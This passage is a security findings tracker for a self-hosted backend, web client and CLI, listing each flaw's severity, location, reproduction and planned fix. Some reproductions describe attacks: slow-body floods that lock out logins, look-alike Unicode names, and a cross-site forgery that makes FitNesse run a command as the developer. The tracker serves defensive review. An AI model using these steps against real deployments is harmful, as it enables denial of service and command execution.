- To close it: One fixed Unicode table for both, or refuse code points unassigned in either; shared test vector
- Fix reviewed on iteration/round-2: 14d3e6b6 (F2 review: held, both 61.11)

### AUTHZ4-7 / R5-AUTHZ-5: Account names still accept combining marks which render as nothing, and unbounded alternating stacks of marks (AUTHZ3-2 fix partial)

- Severity: Low; CONFIRMED; caused by c03b7113 (incomplete)
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (ed39641d)
- Scope: Backend
- Relevance: Fix if cheap: look-alike account names need a hostile Member; add U+2D7F and U+1BC9D-1BC9E to the invisible list and limit marks per base
- Where: eds-api/.../common/NameRule.java:84-91, isAccountMark
- Reproduction: inviteMember with newAccountName alice+U+2D7F, alice+U+1BC9D or a+20 alternating marks: 200.
- To close it: Add U+2D7F and U+1BC9D-1BC9E to the invisible list; limit marks per base character; UTS #39 skeleton
- Owner decision: account name allow-list and look-alike skeleton (the owner backlog)
- Fix reviewed on iteration/round-2: ed39641d (F2 review: held, both refused, more than 3 marks refused)
- Re-found in round 5 (R5-AUTHZ-5): account and display names accept U+FFFC (object replacement character), PoC authz/t12.py, t13.py (`createMember` with `newAccountName` of just that character and of `x` + U+FFFC + `y`: 200); every other invisible class tried was refused. The parked allow-list refuses it; if the parked fix is not taken, add U+FFFC (and the other symbols which render as nothing, not U+FFFD) to `NameRule.isInvisible`.

### AUTHZ4-8 / RUNE4-3: Rune's clearing of a copied recovery code can fail silently and wipes unrelated clipboard content

- Severity: Low; SUSPECTED; caused by bc4f9a69
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (d0b7ecbd, b211b314)
- Scope: Rune
- Relevance: Fix if cheap: clear only if the clipboard still holds the code, retry on focus
- Where: webui/src/secret-clipboard.ts clear; components/recovery-code-dialog.ts
- Reproduction: Copy the recovery code and switch to another app; after 60 s writeText('') is refused without focus and the code stays on the clipboard.
- To close it: Retry on focus/visibilitychange while copied; clear only if readText still equals the secret; word the UI as tries to empty
- Fix reviewed on iteration/round-2: d0b7ecbd, b211b314 (F4 review: broken as F4-5, fixed by b211b314)

### AUTHZ4-9: Tolk reads a group- or world-readable TOLK_PASSPHRASE_FILE with only a warning

- Severity: Low; CONFIRMED; caused by 7a1f7b34
- Status: Open (parked fix). code at feature/refactor: access.go:126 "It is still read", only a warning at :136
- Scope: Tolk
- Relevance: Owner decision: question: Tolk refuses an exposed TOLK_PASSPHRASE_FILE without an override? Now: warns and reads it
- Where: eds-cli/internal/service/access.go:106-137
- Reproduction: chmod 644 the TOLK_PASSPHRASE_FILE and run tolk: a warning is printed and the file is used.
- To close it: Refuse when mode & 0o077 != 0 unless an explicit override is set
- Owner decision: Tolk refuses an exposed TOLK_PASSPHRASE_FILE without override? (the owner backlog)
- Also (F4-7, read in `feature/refactor`): an empty TOLK_PASSPHRASE_FILE is read as the passphrase "" without a word (access.go ContainerPassphrase); the error that follows is a wrong-passphrase answer. Info, same file.
- Fix reviewed on iteration/round-2: 33abc91d, 88b1093b (F4 review: held; empty file F4-7 fixed by 88b1093b)

### AUTHZ4-10: Dense scripts (CJK) are refused below 15 code points regardless of their entropy

- Severity: Info; SUSPECTED
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (14d3e6b6)
- Scope: Backend
- Relevance: Owner decision: question: dense scripts priced at 10 bits a symbol and the 15 code point floor? Now: a 12-hanzi passphrase is refused
- Where: EntropyVerifier.java:367, 650-663
- Reproduction: A random 12-hanzi passphrase (~150 bits) is refused as too short.
- To close it: Document it, or weight the length by script
- Owner decision: dense scripts cost 10 bits per symbol, false refusals near the floor (the owner backlog)
- Fix reviewed on iteration/round-2: 14d3e6b6, e6ea413c (F2 review: closed; cheap dense patterns F2-2 fixed by e6ea413c)

### CRYPTO4-2 / BLACKBOX4-11: RUNNING.md's list of sealed columns misses the names (SECURITY.md said that display names and avatars are not sealed: fixed by the rewrite of 2026-12-03)

- Severity: Info; CONFIRMED; caused by 1f798093, 469d6148
- Status: Partly (SECURITY.md rewritten on 2026-12-03, not yet committed); rest: RUNNING.md sealed list. SECURITY.md no longer says that display names and avatars are changeable (it says the names are sealed: "What the database holds, and what someone who only has the database can do"); RUNNING.md:328-329 still lists what is sealed without the names; the F4 fix 1aa1271b on iteration/round-2 would do the RUNNING.md part
- Scope: Docs
- Relevance: Fix if cheap: add the names to RUNNING.md's list (the SECURITY.md part is done)
- Where: accessories/design/SECURITY.md, "What the database holds, and what someone who only has the database can do" (fixed); RUNNING.md:328-329 ("Sealed rows and repairs")
- Reproduction: update eds_members set display_name='admin' where name='carol' as RUNNING.md allows: members list 592 and carol's login 401.
- To close it: Add name, display_name and avatar to RUNNING.md's list of sealed columns (SECURITY.md: done)
- Fix reviewed on iteration/round-2: 1aa1271b (F4 review: not re-attacked)

### CRYPTO4-3: The login operation text still says any request with an account name and a passphrase claims a fresh stone

- Severity: Info; CONFIRMED; caused by 69da6e0b
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (1aa1271b)
- Scope: Backend
- Relevance: Fix if cheap: contract text of the login; one sentence and openapi.json
- Where: eds-core/.../openapi/operations/members.md:81; eds-api/.../openapi.json:8467
- Reproduction: Read the login operation text against ProcessMemberManager (claim only for LOGIN): another request with the claim code is answered as an unknown account.
- To close it: Say "a login or the MasterKey request (no other request)" and regenerate openapi.json
- Fix reviewed on iteration/round-2: 1aa1271b (F4 review: not re-attacked)

### HTTP4-1 / R6-HTTP-1 / R6-BBOX-1: One anonymous source fills the heap budget of the request bodies, and every login and JSON request of everybody else gets 503 for minutes

- Severity: High; CONFIRMED; caused by 996f91e0
- Status: Open (parked fix). code at feature/refactor: BodyReceiver PER_SOURCE 32 and one budget for all sources; fix only on iteration/round-2
- Scope: Backend
- Relevance: Fix if cheap: temporary denial of service by an outside flood, no data loss; closes with the topic 'Simple source-independent limits on slow bodies and downloads' (whole-body deadline, size classes, stone-wide budget)
- Where: eds-quarkus/.../BodyReceiver.java:96-124, 243-271; BodyGate.java take
- Reproduction: From one address hold 10 login bodies of Content-Length 16 MiB, sent all but 64 KiB, then silent: every other source's login answers 503 for ~8.5 min.
- To close it: Per-source share of the budget, revoke the largest body of the source holding most, pace from the last byte or a whole-body deadline
- Fix reviewed on iteration/round-2: 78d4315d, fa65b8d9 (F1 review: large-body variant F1-1 broken, fixed by fa65b8d9)
- Re-found in round 6 (R6-HTTP-1): the same flaw and fix (a per-source share of the body budget: `BodyReceiver.java :107, :122, :243-250`; `BodyLimit.limitOf` gives every JSON body 16 MiB); the point that unauthenticated endpoints need no 16 MiB limit is the size classes of the parked topic. Reviewer: Medium
- Re-found in round 6 (R6-BBOX-1): the same flaw and fix idea (`BodyGate.take` is global, the per-source count counts bodies not bytes)

### HTTP4-2 / NEW-8 / R5-BBOX-5 / R6-HTTP-3 / R6-BBOX-2: Behind a proxy which isn't trusted (the new default), one client keeps the 32 body places of all clients with ~3 one-byte bodies a second

- Severity: High; CONFIRMED; caused by ef28b7c4, 996f91e0
- Status: Open (parked fix). code at feature/refactor: PER_SOURCE 32 with renewable 10 s grace; the owner backlog topic 5 parks the body-slot design (T5-1 shows it via nginx)
- Scope: Backend
- Relevance: Fix if cheap: temporary denial of service behind an untrusted proxy, no data loss; closes with the topic 'Simple source-independent limits on slow bodies and downloads' (no renewable grace); the trusted-proxy default stays an owner decision; the Caddy part is Ops
- Where: BodyReceiver.java:92-96; BodyGate.java start; SourceFilter/TrustedProxies; stone Caddy template
- Reproduction: Through a streaming proxy keep 32 login bodies of Content-Length 100 open with one byte each, renewed every 8 s: the other clients' bodies get 503.
- To close it: Buffer non-upload bodies in the Caddy example, tell the shared body places in the docs, no fresh grace for renewals
- Owner decision: trusted-proxy default (none now) or a precise mechanism (the owner backlog)
- Fix reviewed on iteration/round-2: 78d4315d, fa65b8d9 (F1 review: per-source count gone; POST to content via nginx F1-2 fixed by fa65b8d9)
- Re-found in round 5 (R5-BBOX-5): PoC blackbox/slow.py from one address: 10 slow bodies answer 200, 40 give 503 for every request of that address (`/version` included) until the stone ends the bodies (10 s grace, then the pace floor), and the attacker repeats; 25 wrong passphrases at `carol` take her next login 1.9 s, at the cap 5 s. `X-Forwarded-For` from an untrusted peer is ignored correctly (three spoofed values did not escape the delay) and warned once. Reviewer: keep the defaults, make `stone check` and the start log warn when the stone sees `X-Forwarded-For` or a private peer address and no proxy is listed, make PER_SOURCE a setting; re-triage after the deployment decision (Low, Medium if a public proxy without body buffering forwards to it).
- Re-found in round 6 (R6-HTTP-3): behind an untrusted proxy the whole group is one source for bodies and pre-AUTH sockets (PER_SOURCE 32, `SocketHub` MAX_WAITING_PER_SOURCE 8, empty trusted list); new idea only: show the state "proxy not trusted" in the status and `/q/health`
- Re-found in round 6 (R6-BBOX-2): all three effects (sockets, bodies, the named login) are in rows (AVAIL-2, AVAIL-3, R2-HTTP-6); the proxy-help wording is in "To close it"

### HTTP4-3 / OPS4-2: The nginx template spools any anonymous body up to 1100 MB to disk before the stone refuses it at 16 MiB

- Severity: Medium; CONFIRMED; caused by 996f91e0
- Status: Partly (e42c5585, 6cdf603a); rest: see details. topic5 review: 1100m now only on the GET/PUT content location, 17m elsewhere; rest F1-4: 17 MiB per connection still spooled, no limit_conn at feature/refactor
- Scope: Ops
- Relevance: Accept: left: 17 MiB per connection still spooled, no limit_conn in the nginx template; proxy template, operations not yet discussed
- Where: accessories/podman/stone helpProxy (nginx server block)
- Reproduction: POST /api/v1/members/login through the nginx template with Content-Length 1153433600: nginx writes it to client_temp before the stone's 413.
- To close it: client_max_body_size 17m in location / and 1100m only for the content upload; client_body_timeout and limit_conn per address
- Fix reviewed on iteration/round-2: 78d4315d, fa65b8d9 (F1 review: F1-4 residual fixed by limit_conn in fa65b8d9)

### HTTP4-4 / BLACKBOX4-1: The fair share of stream places is defeated by spreading the places over sources: one place per address keeps everybody else out

- Severity: Medium; CONFIRMED; caused by 3e24b752
- Status: Open (parked fix). code at feature/refactor: StreamLimit compares Members only within the asker's source
- Scope: Backend
- Relevance: Fix if cheap: temporary denial of downloads by Members over many addresses, no data loss; closes with the topic 'Simple source-independent limits on slow bodies and downloads' (per-download total deadline and pace floor, stone-wide cap, no per-source shares)
- Where: eds-core/.../stream/StreamLimit.java:253-266, 330-345 fairShare; TrustedProxies key
- Reproduction: Three Members hold 16 never-read downloads, one from each of 16 addresses: the admin's download from another source gets 503 10/10.
- To close it: Compare Members stone-wide when no source holds two more; IPv6 /56 or /48 key for this limit
- Owner decision: fair shares of stream places are best effort (the owner backlog)
- Fix reviewed on iteration/round-2: 78d4315d (F1 review: held, 6/6 served)

### HTTP4-5 / R5-HTTP-5: Every aborted, too slow or revoked download is logged as an ERROR with a full stack trace and a reference

- Severity: Low; CONFIRMED; caused by 4afcf2c6
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (78d4315d, fa65b8d9)
- Scope: Backend
- Relevance: Fix if cheap: log noise in normal use; log client aborts at DEBUG without a reference
- Where: eds-core/.../services/FailureMapper.java:66-69; CommonService.java:206-208
- Reproduction: Open GET /data/<id>/content and close after the first bytes in a loop: 200 aborts give 34 ERROR entries with stack (~229 KB of log).
- To close it: Treat client aborts and response-stream IOExceptions as the client's: DEBUG or a summary, no reference
- Fix reviewed on iteration/round-2: 78d4315d, fa65b8d9 (F1 review: held for downloads; non-download answers F1-3 fixed by fa65b8d9)
- Re-found in round 5 (R5-HTTP-5; the cause named in this row, 4afcf2c6, with the stream limits 974b6000 and 3e24b752): PoC http/: a download read with `curl --limit-rate 1k` gives `INFO WriteDeadline A download was ended` and then `ERROR CommonService A request which no endpoint answered failed with error (reference ...) ... ClientAbortException` with a full stack trace; the response had started, so nobody sees the reference; the ERROR makes monitoring on ERROR and the StatusCollector failure counts report a fault of the stone for what the client did. Reviewer's fix: in FailureMapper (or `streamOf`) treat `ClientAbortException` and `ContentException.isRetryable()` as non-errors at INFO or DEBUG without a reference.

### HTTP4-6 / DATA4-5 / BLACKBOX4-5: An upload whose place is revoked is answered "406 VERIFICATION_WARNING: The upload failed and was rolled back: null"

- Severity: Low; CONFIRMED; caused by 3e24b752
- Status: Open (parked fix). code at feature/refactor: UploadDataManager:264 still VERIFICATION_WARNING + rootMessage
- Scope: Backend
- Relevance: Fix if cheap: wrong answer text; map a revoked place to SERVICE_BUSY
- Where: eds-core/.../managers/UploadDataManager.java:263-265, 334-341
- Reproduction: 16 uploads hold every place from one source; a download from another source revokes the slowest, which is answered 406 "...rolled back: null".
- To close it: Map a revoked place to SERVICE_BUSY with StreamLimit.REVOKED; never pass a null or foreign root message
- Fix reviewed on iteration/round-2: 78d4315d (F1 review: held, 503 with the reason)

### HTTP4-7 / BLACKBOX4-10: The answers of the body reception and of failures don't match the contract (408/411 with returnCode 406, no 408/411/413/503 in openapi, raw constraint violation)

- Severity: Low; CONFIRMED; caused by 996f91e0, 4afcf2c6
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (78d4315d, fa65b8d9)
- Scope: Backend
- Relevance: Fix if cheap: API contract: document 408/411/413/503 with matching return codes, map ConstraintViolationException
- Where: BodyReceiver.java:268-269; BodyLimit.java:165-167; FailureMapper; openapi.json
- Reproduction: Send a slow body (HTTP 408, returnCode 406), a chunked body (411, 406), or POST /members/login with body null (400 naming login.arg0).
- To close it: Document 408/411/413/503, matching return codes, name the stone-wide budget, map ConstraintViolationException to an EDS answer
- Fix reviewed on iteration/round-2: 78d4315d, fa65b8d9 (F1 review: held; F1-5 leftovers fixed by fa65b8d9)

### HTTP4-8: TLS 1.2 still offers CBC suites with SHA-1 MACs

- Severity: Info; CONFIRMED
- Status: Accepted (small groups: TLS configuration, parked). code at feature/refactor: no quarkus.http.ssl.cipher-suites in application.properties
- Scope: Ops
- Relevance: Accept: TLS configuration, operations not yet discussed; CBC-SHA1 suites are not practically broken
- Where: eds-quarkus/src/main/resources/application.properties (no cipher-suites)
- Reproduction: openssl s_client -tls1_2 -cipher ECDHE-RSA-AES128-SHA against the TLS stone: handshake succeeds.
- To close it: Set quarkus.http.ssl.cipher-suites to ECDHE AEAD suites and TLS 1.3, or document proxy TLS termination
- Fix reviewed on iteration/round-2: b9699f1f (F1 review: held)

### DATA4-1: An upload which runs across the end of a Circle Secret rotation deadlocks with it, and the upload is lost

- Severity: Low; CONFIRMED; caused by 00ae132a
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (58710626)
- Scope: Backend
- Relevance: Fix if cheap: an upload across the end of a rotation fails with 503 (the client is told, retries), no stored data lost; take the retiring key row first in RotationManager.end()
- Where: eds-core/.../managers/RotationManager.java:269-296; UploadDataManager.java:139-207
- Reproduction: Bob streams a ~20 s first-content upload; 3 s in, alice rotateCircle; at the end PostgreSQL detects a deadlock and the upload is 503, object without content.
- To close it: Take the retiring key row first in end() (or SKIP LOCKED), or let the upload hold its Trustee row before writing content
- Fix reviewed on iteration/round-2: 58710626, cf472813 (F3 review: closed)

### DATA4-2: Any Member can block every passphrase login of the stone for a minute at a time (own Member row held FOR SHARE while a delete of a Circle waits)

- Severity: Medium; CONFIRMED; caused by d106c886
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (58710626: eds_attempts table, NOWAIT delete)
- Scope: Backend
- Relevance: Fix if cheap: temporary block of logins by a Member, only with the non-default lock (eds.auth.max.failed.attempts > 0), no data loss; the topic 'Simple source-independent limits on slow bodies and downloads' bounds the slow upload which holds it; the NOWAIT delete of 58710626 closes it
- Where: ProcessCircleManager.java:358-367; CommonDao.java:453-465, 1060-1086 beginAttempt
- Reproduction: With max failed attempts > 0, alice deletes a Circle with a slow upload in it; logins for alice from 4 sources hold all passphrase places; everyone else gets 503.
- To close it: Count attempts outside eds_members or with NOWAIT/lock_timeout; do not wait for content rows while holding the requester's row
- Fix reviewed on iteration/round-2: 58710626 (F3 review: closed, 0.2 s logins)

### DATA4-3: Two administrators who delete each other deadlock; the Stone Administrator's deletion is the one rolled back

- Severity: Low; CONFIRMED; caused by d106c886
- Status: Accepted (small groups: two administrators deleting each other; nothing lost). round-4 fix only on iteration/round-2 (58710626)
- Scope: Backend
- Relevance: Accept: needs two administrators deleting each other at once; one is refused, nothing lost
- Where: eds-core/.../managers/ProcessMemberManager.java:907-932 processDeleteAsAdmin
- Reproduction: The Stone Administrator deletes opsadmin while opsadmin deletes the Stone Administrator: 40P01 deadlock, the Stone Administrator's request is answered conflict.
- To close it: Refuse by role before any lock, or take the two Member rows in ID order
- Fix reviewed on iteration/round-2: 58710626 (F3 review: closed)

### DATA4-6: ClaimWatch never forgets a refused claim; after 1000 distinct ones a new hold of a claim is not watched

- Severity: Info; SUSPECTED
- Status: Open (parked fix). code at feature/refactor: refused() returns false at MAX_WATCHED before dropping stale entries
- Scope: Backend
- Relevance: Fix if cheap: drop entries older than FORGET_MILLIS before the size check in ClaimWatch.refused
- Where: eds-core/.../peers/ClaimWatch.java:96-110 refused
- Reproduction: Hold 1000 distinct claims once, then hold a real job's advisory lock for good: it is neither counted nor logged.
- To close it: Drop entries older than FORGET_MILLIS before the size check and in overdue()
- Fix reviewed on iteration/round-2: 8d034fb8 (F3 review: closed)

### RUNE4-1: Repeating calendar events written by one Member freeze every Member's Rune for tens of seconds after each login, every 30 minutes and after each change

- Severity: Medium; CONFIRMED; caused by independent (missed by 90aad708)
- Status: Accepted (small groups: hostile Member needed). round-4 fix only on iteration/round-2 (d0b7ecbd, 1eb1433e)
- Scope: Rune
- Relevance: Accept: needs a hostile Member writing crafted repeating events
- Where: webui/src/features/calendar.ts:116-133, 580-621; reminders.ts:56-124
- Reproduction: bob adds 40 events with DTSTART;TZID year 1000 and RRULE:FREQ=MONTHLY; the admin's tab is unresponsive 39 s after login.
- To close it: Arithmetic skip-ahead for all rules and COUNT, cached Intl formats, a total step budget per pass, yield between rooms
- Fix reviewed on iteration/round-2: d0b7ecbd, 057bde81, 1eb1433e, 988b01bf (F4 review: broken as F4-1 day-32 bypass, fixed by 1eb1433e, 988b01bf)

### RUNE4-4: Forgot your passphrase: when the login after a successful recovery fails, Rune shows a raw error and a second press says the code is wrong

- Severity: Info; CONFIRMED; caused by 18daae8e
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (d0b7ecbd)
- Scope: Rune
- Relevance: Fix if cheap: keep the recovered state and retry only the login
- Where: webui/src/account.ts:196-215; components/account-recovery-dialog.ts:47-65
- Reproduction: Recover with a valid code and drop the following login once: raw error, then "the account recovery code is not right" though the passphrase changed.
- To close it: After updateMember succeeds keep the recovered state, retry only the login, clear the code
- Fix reviewed on iteration/round-2: d0b7ecbd (F4 review: held)

### RUNE4-5: Rune's mirror of the name rule mangles names the stone takes (emoji sequences) and depends on the browser's Unicode version

- Severity: Info; CONFIRMED; caused by 94479ee5
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (2fb76ffa)
- Scope: Rune
- Relevance: Fix if cheap: mirror isEmojiPart in name-rules.ts
- Where: webui/src/e2e/name-rules.ts:27-45; components/plans-pane.ts:73
- Reproduction: A chamber name with a ZWJ emoji sequence, a keycap or a subdivision flag is shown with U+FFFD; plan guest names pass no rule.
- To close it: Mirror isEmojiPart (ZWJ, keycap, flag tags); run guest names through shownName
- Fix reviewed on iteration/round-2: 2fb76ffa (F2 review: not run, read only)

### RUNE4-6: Plans written by Tolk which Rune's new form checks show as damaged

- Severity: Info; SUSPECTED; caused by 90aad708
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (642dd87c)
- Scope: Rune
- Relevance: Fix if cheap: refuse an empty split and shares over 1,000,000 in Tolk (Tolk part)
- Where: webui/src/features/shapes.ts:37-48; eds-cli/internal/commands/plan.go:112-128, 412-415
- Reproduction: tolk plan correct <plan> <expense> --split "," (or a share of 2000000), then open the plan in Rune: the expense shows as damaged.
- To close it: Refuse an empty split and shares over 1,000,000 in Tolk; shared examples in both test suites
- Fix reviewed on iteration/round-2: 642dd87c, 6b0dc415 (F4 review: remaining shape differences F4-3 fixed by 6b0dc415)

### RUNE4-7: The location pane reads every track entry of the last day, and a READ Member can add them without limit

- Severity: Low; SUSPECTED
- Status: Accepted (small groups: hostile Member needed). round-4 change only on iteration/round-2 (057bde81 per-member cap)
- Scope: Rune
- Relevance: Accept: needs a hostile Member adding tracks without end
- Where: webui/src/components/location-pane.ts:72-73; features/declarations/location.json
- Reproduction: A READ Member adds ~50,000 track entries over the socket; every Member opening the location pane downloads and decodes them all.
- To close it: Fetch tracks only for the opened Member, newest first with a bound; per-Member cap in the declaration
- Owner decision: track 60 an hour default right? (the owner backlog)
- Fix reviewed on iteration/round-2: 057bde81 (F3 review: per-Member rate held; pane still reads all tracks)

### RUNE4-8: The invitation dialog says the link expires after 7 days, whatever the stone's setting

- Severity: Info; CONFIRMED
- Status: Open (parked fix). code at feature/refactor: invite-dialog.ts:79 literal "expires after 7 days"
- Scope: Rune
- Relevance: Fix if cheap: show the stone's value or no number
- Where: webui/src/components/invite-dialog.ts:79
- Reproduction: Set eds.invitation.timeout.hours to 24 and open the invite dialog: it still says 7 days.
- To close it: Show the stone's value, or no number
- Fix reviewed on iteration/round-2: d0b7ecbd (F4 review: held)

### F4-3: Rune and Tolk read entries by different rules: the `at` of a position, very large numbers, deep nesting

- Severity: Low; CONFIRMED on the parked tree (PoC `.f4/shape-poc.ts` and the Go twin over `shape-cases.json`: 10 of 24 crafted cases differ; all 57 shared examples agree); in `feature/refactor` for `at` by reading both checks
- Status: Accepted (small groups: hostile Member needed). parked fix 6b0dc415 (the F4 review of 770ae229 found it; related to RUNE4-6)
- Scope: Rune (touches Tolk)
- Relevance: Accept: needs a hostile Member writing entries by hand; one client shows what the other hides, nothing is lost or readable that was not
- Where: webui/src/features/location.ts:28 (`Date.parse`); eds-cli/internal/features/location.go:38 (`time.Parse(time.RFC3339, ...)`); Tolk's JSON decoding of entries (numbers beyond float64, nesting beyond 10,000)
- Reproduction: Write positions with `"at"` as `"2026-11-15"`, `"2026"`, `"2026-02-30T10:00:00Z"`, `"2026-11-15t10:00:00z"` (Rune reads, Tolk damaged) or `"2026-11-15T10:00:00+24:00"` (the other way round); any entry with `1e400` or nesting deeper than 10,000 in an unknown field (Rune reads, Tolk damaged).
- To close it: One strict rule for `at` in both (RFC 3339 with `Z` or an offset within 23:59, a real calendar date; in Rune a pattern and a round-trip, not `Date.parse`); Tolk decodes with `UseNumber` and both apply one depth limit; the cases go into shapes-examples.json.
- Not re-run on `feature/refactor`: the number and nesting cases (the decoders are the parked tree's); the `at` difference is read from both sources there.

### F4-4: The same RRULE repeats differently in Rune and Tolk (INTERVAL, COUNT, UNTIL read by different rules)

- Severity: Low; CONFIRMED on the parked tree (PoC `.f4/rule-poc.ts` and the Go test of the same lines); in `feature/refactor` by reading both parsers
- Status: Accepted (small groups: hostile Member needed). parked fix 1eb1433e (one grammar for both)
- Scope: Rune (touches Tolk)
- Relevance: Accept: needs a hostile Member writing an event by hand; the room's calendar says different things to Rune and Tolk users, nothing else
- Where: webui/src/features/calendar.ts:242-250 (`Number()`, a prefix pattern for UNTIL); eds-cli/internal/features/calendar.go:333-339 (`strconv.Atoi`, a full match of the time)
- Reproduction: `FREQ=DAILY;INTERVAL=2.9`, `COUNT=1e3`, `COUNT= 3`, `UNTIL=20261231X`: Rune reads an interval, a count and an end; Tolk reads every day, forever, for all four. `UNTIL=20261399` is taken by both as 2026-13-99.
- To close it: One grammar: digits only for INTERVAL and COUNT, a full and valid date or date-time for UNTIL, else the rule is unknown in both; a shared example set like shapes-examples.json.

### OPS4-3: stone help masterkey tells every stone to run masterkey generate --next; each gets a different next MasterKey and all but one lock at the take-over

- Severity: Medium; CONFIRMED; caused by independent (help text from 9d98cab1)
- Status: Partly (fa5e8549, aa4c4c1d); rest: TOPIC6-6. topic6 review: texts fixed (made ONCE, SAME file); rest TOPIC6-6: no early server ERROR, MasterKey.java:832 still answers "try again"
- Scope: Ops
- Relevance: Accept: left: TOPIC6-6; several stones on one database, operations not yet discussed
- Where: accessories/podman/stone:601-611 helpMasterKey; MasterKey.java:832 "loads it: try again"
- Reproduction: Two stones on one database each run generate --next and restart, then north runs masterkey rotate: the other stone answers 591 "try again", then locks.
- To close it: Help: generate once and copy the file; rotate prints a fingerprint; server logs an ERROR when the NEXT row doesn't match the stone's next source
- Fix reviewed on iteration/round-2: 547a3dba (fingerprint; F4 review: not re-attacked)

### OPS4-4: stone check reports [OK] for trusted-proxy lists which trust everybody or every process of the host (0.0.0.0/0, ::/0, ::ffff:127.0.0.1, own address)

- Severity: Low; CONFIRMED; caused by ef28b7c4
- Status: Accepted (small groups: operations, parked). round-4 fix only on iteration/round-2 (547a3dba, 217ce0ee)
- Scope: Ops
- Relevance: Accept: stone check of the trusted-proxy list; operations not yet discussed
- Where: accessories/podman/stone:1179-1204 trustsThisHost; SourceFilter start warning
- Reproduction: EDS_TRUSTED_PROXIES=0.0.0.0/0 (or the host's LAN address) and stone check: [OK] Trusts the proxies.
- To close it: Flag ranges containing loopback, prefixes shorter than /8 (v4) or /32 (v6), mapped forms and the host's own addresses
- Fix reviewed on iteration/round-2: 547a3dba, 217ce0ee (F4 review: hex mapped forms F4-6 fixed by 217ce0ee)

### OPS4-5: FitNesse's saveAccount responder writes a password file into eds-testing/ without the login; the lock-down list and eds.sh's check don't cover it

- Severity: Low; CONFIRMED; caused by e96ce24a
- Status: Accepted (small groups: developer tooling only). code at feature/refactor: plugins.properties Responders= lists only the five responders, no saveAccount
- Scope: Ops
- Relevance: Accept: FitNesse, developer tooling only
- Where: eds-testing/plugins.properties:9; eds.sh:1092
- Reproduction: curl -u eds:whatever -d 'changePassword=1&...' 'http://127.0.0.1:2080/?responder=saveAccount': 303 and eds-testing/passwords.txt written.
- To close it: Map saveAccount and account to NotFoundResponder, check them in eds.sh, ignore passwords.txt in git
- Fix reviewed on iteration/round-2: d9235b94 (F4 review: held; CSRF F4-2 addressed by 5c81a19e)

### F4-2: FitNesse started by eds.sh: while the developer's browser holds the login, any web page can save a page with a COMMAND_PATTERN and run it

- Severity: Medium; CONFIRMED (PoC `.f4/fit-csrf.sh` against FitNesse started as eds.sh does: the server side, as a browser with cached Basic credentials sends it)
- Status: Accepted (small groups: developer tooling only). parked fix 5c81a19e (a guard of the login refuses what asks for it when the browser says it comes from another site); there before the parked streams, and RUNNING.md:1648 names the COMMAND_PATTERN but not that a form in the browser can send it
- Scope: Ops
- Relevance: Accept: FitNesse, developer tooling only; needs a developer who is logged in to FitNesse in the browser and visits a hostile page
- Where: eds.sh:1116 (`-lh -o -a`, Basic login); eds-testing/plugins.properties (`saveData` and `test` stay on, by design)
- Reproduction: With FitNesse started as eds.sh does and the login cached in the browser: `POST /AnyPageTest?responder=saveData` (form, foreign `Origin`) with `!define COMMAND_PATTERN {touch /tmp/proof}` and a slim table, then `GET /AnyPageTest?responder=test`: the command runs as the developer. FitNesse checks neither Origin, Referer nor a token.
- To close it: Say plainly in RUNNING.md and in the start message that a page in that browser can run commands as you, and open FitNesse in a separate profile or a private window; better, refuse POSTs and test/suite GETs whose Origin or Referer is not FitNesse's own (the parked guard), or a per-start random path prefix. Related: R2-OPS-2, OPS3-2, OPS4-5.

### OPS4-7: The scripts strip every blank from an operator-chosen claim code; the stone trims only, so a code with an inner space can't be claimed with masterkey load

- Severity: Info; SUSPECTED
- Status: Accepted (small groups: operations, parked). round-4 fix only on iteration/round-2 (a482c823)
- Scope: Ops
- Relevance: Accept: scripts and an operator-chosen claim code; operations not yet discussed
- Where: accessories/podman/stone:1685; eds.sh:1247; ClaimCode.java:253
- Reproduction: EDS_CLAIM_CODE='four random words here 2026' and stone masterkey load on a new stone: 401.
- To close it: Strip only leading/trailing blanks in the scripts, or ignore blanks in the stone
- Fix reviewed on iteration/round-2: a482c823, c4a0a635, d6e6f09e (F2 review: closed; edge cases F2-8 fixed by d6e6f09e)

### OPS4-8: RUNNING.md's Encrypting in the Client walk-through fails: the stone refuses a PEM public key

- Severity: Info; CONFIRMED; caused by independent (publicKey charset of b4007a18)
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (1aa1271b)
- Scope: Docs
- Relevance: Fix if cheap: Base64 the DER key in the RUNNING.md example
- Where: RUNNING.md:1551-1600; ProcessMemberRequest.java:457
- Reproduction: Run the walk-through block literally against a test stone: updateMember with a PEM publicKey gets 406, the end prints "Error getting password".
- To close it: Base64 the DER key in the example and check the return codes
- Fix reviewed on iteration/round-2: 1aa1271b (F4 review: held, walk-through ran)

### OPS4-9 / R5-BBOX-12: Docs not following the round-3 changes: Rune's account recovery "still to come", the claim banner "kept in memory only"

- Severity: Info; CONFIRMED; caused by 18daae8e
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (1aa1271b)
- Scope: Docs
- Relevance: Fix if cheap: update the three texts (the claim banner in ClaimCode.java is Backend)
- Where: RUNNING.md:446-450, 767; ClaimCode.java:197
- Reproduction: Read RUNNING.md:446-450 and the claim banner against the running code and podman logs.
- To close it: Update the three texts
- Fix reviewed on iteration/round-2: 1aa1271b (F4 review: not re-attacked)
- Re-found in round 5 (R5-BBOX-12; reviewer: the claim-code work is recent, so a miss of it, here already known): the claim banner (`ClaimCode` WARN block, "shown this once, kept in memory only") is true of the process only; `stone` (`claimCodeFromLog`) tells the user the code is in `eds.log`, and the rotated logs (10 MB x 5) keep it after the claim, where it is worthless; before the claim whoever reads the log can claim. Claim races behave (4 concurrent claims: one winner, a replay answers 401). Reword to "printed once in the log"; optionally print the code only to the console, not the file appender.

### OPS4-10: The image build can't work offline: --no-cache and apk upgrade --no-cache need the Alpine mirrors, and nothing says so

- Severity: Info; CONFIRMED
- Status: Accepted (small groups: build tooling, parked). round-4 change only on iteration/round-2 (770ae229)
- Scope: Ops
- Relevance: Accept: offline image build; operations not yet discussed
- Where: eds.sh:311; accessories/podman/Containerfile:35
